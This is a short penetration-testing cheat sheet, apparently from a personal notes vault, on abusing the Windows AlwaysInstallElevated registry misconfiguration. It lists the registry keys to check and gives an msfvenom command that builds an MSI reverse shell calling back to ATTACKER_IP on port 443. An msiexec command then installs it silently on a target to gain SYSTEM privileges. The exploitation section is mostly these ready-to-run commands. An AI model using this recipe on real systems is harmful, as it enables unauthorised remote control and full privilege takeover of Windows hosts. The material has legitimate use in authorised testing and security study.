---
tags:
  - windows
  - privilege-escalation
---
# Windows - AlwaysInstallElevated

A Windows Registry misconfiguration that lets low-privileged users install `.msi` packages with **`SYSTEM`** privileges.

## Registry Keys to Check
Both keys must be set to `1` (if only one is `1`, the vulnerability is not exploitable):
```text
HKLM\SOFTWARE\Policies\Microsoft\Windows\Installer\AlwaysInstallElevated = 1
HKCU\SOFTWARE\Policies\Microsoft\Windows\Installer\AlwaysInstallElevated = 1
```

## Exploitation
1. Generate a malicious MSI reverse shell:
```bash
msfvenom --platform windows -a x64 -p windows/x64/shell_reverse_tcp LHOST=ATTACKER_IP LPORT=443 -f msi -o rev.msi
```
2. Run it quietly on the target via `cmd`:
```cmd
msiexec /quiet /qn /i rev.msi
```
- `/quiet` — No dialog boxes or prompts.
- `/qn` — Minimal/no UI output.
- `/i` — Install the MSI package.

*Tip: Sometimes running `.msi` payloads via a raw `cmd` shell fails—if so, try connecting over RDP (`xfreerdp3`) and running it there.*

## Related
- [[msfvenom - Reverse Shell Payloads]]
- [[xfreerdp3 - RDP Client]]